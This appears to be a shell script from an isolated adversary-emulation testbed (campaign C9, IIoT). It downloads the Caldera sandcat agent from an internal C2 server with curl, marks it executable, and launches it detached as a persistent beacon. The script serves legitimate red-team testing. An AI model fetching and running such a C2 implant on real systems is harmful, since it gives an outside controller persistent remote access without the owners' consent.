#!/bin/sh
# Deploys the Caldera agent (sandcat) on the attacker host atk and makes it beacon to the
# internal C2 server (campaign C9). Testbed WITHOUT Internet: the binary is downloaded from the
# caldera server (same supervision zone), which compiles it. Started by the orchestrator at the beginning
# of campaign C9; the agent is stopped at the end of the operation.
set -eu
SERVER="${CALDERA_SERVER:-http://caldera:8888}"
GROUP="${CALDERA_GROUP:-iiot}"
# /atk and not /tmp: the /tmp tmpfs of the container is mounted noexec (Docker default).
AGENT="/atk/sandcat"

# The server may still be starting (Go compilation): retry the download.
i=0
while [ "$i" -lt 30 ]; do
    if curl -sf --max-time 30 -X POST -H "file:sandcat.go" -H "platform:linux" \
         "$SERVER/file/download" -o "$AGENT" && [ -s "$AGENT" ]; then
        break
    fi
    i=$((i + 1)); sleep 3
done
[ -s "$AGENT" ] || { echo "echec: binaire sandcat non recupere depuis $SERVER" >&2; exit 1; }
chmod +x "$AGENT"

# Detaches the agent from the `exec` session so that it survives its return (persistent beacon).
if command -v setsid >/dev/null 2>&1; then
    setsid "$AGENT" -server "$SERVER" -group "$GROUP" >/tmp/sandcat.log 2>&1 </dev/null &
else
    nohup "$AGENT" -server "$SERVER" -group "$GROUP" >/tmp/sandcat.log 2>&1 </dev/null &
fi
echo "sandcat lancé (groupe $GROUP, serveur $SERVER) -> /tmp/sandcat.log"
